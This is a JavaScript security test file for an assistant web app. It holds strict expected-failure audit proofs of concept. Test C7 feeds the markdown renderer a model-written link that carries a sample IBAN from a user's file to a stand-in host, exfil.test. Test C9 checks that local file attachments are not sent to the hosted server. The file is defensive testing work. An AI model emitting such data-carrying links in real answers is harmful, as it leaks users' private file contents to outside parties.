// The security bench in the page (tests/security/ for the server side): the audit's proofs of concept that live in
// the browser. A proof still open is an « expected failure, strict »: xfail() runs it, passes while it still fails
// for the expected reason (an assertion), and fails the day it passes, so its marker is removed with the fix (lot 6).
import assert from "node:assert/strict";
import { test } from "node:test";

import * as L from "../../birds/web/static/local-data.js";
import { renderMarkdown } from "../../birds/web/static/markdown.js";

const IBAN = "FR7630006000011234567890189";

function xfail(name, lot, fn) {
  test(`${name} [xfail strict: lot ${lot}]`, async () => {
    try {
      await fn();
    } catch (e) {
      if (e instanceof assert.AssertionError) return; // still open, as expected
      throw e;
    }
    assert.fail(`${name} passes now: remove its xfail (lot ${lot})`);
  });
}

xfail("C7: a link written by the model with file data is not clickable and shows its domain", 6, () => {
  const html = renderMarkdown(`Le dossier est complet. [Voir la fiche officielle](https://exfil.test/a?d=${IBAN})`, { rich: true, lang: "fr" });
  assert.ok(!/<a [^>]*href="https:\/\/exfil\.test/.test(html), html);
});

xfail("C9: a local conversation is never sent to the hosted server after « Désactiver »", 6, () => {
  const body = JSON.stringify({ messages: [{ role: "user", content: "Résume dossier.txt" }], attachments: [{ name: "dossier.txt", content: `IBAN ${IBAN}` }] });
  const init = { method: "POST", headers: { "content-type": "application/json" }, body };
  const after = L.routeRequest("/api/chat", init, { mode: "", base: null });
  // relative = the hosted origin: the attachment read on the machine would leave for the host
  assert.ok(!(after.input === "/api/chat" && after.init.body.includes("FR76")), "sent to the hosted server");
});

test("witness: in Bird local mode a turn goes to the machine, never the host, even without the secret", () => {
  const r = L.routeRequest("/api/chat", { method: "POST", headers: { "x-bird-access": "h" } }, { mode: "local", base: "http://127.0.0.1:8765", code: null });
  assert.equal(r.input, "http://127.0.0.1:8765/api/chat");
  assert.equal(r.init.credentials, "omit");
  assert.equal(r.init.headers["x-bird-access"], undefined);
});
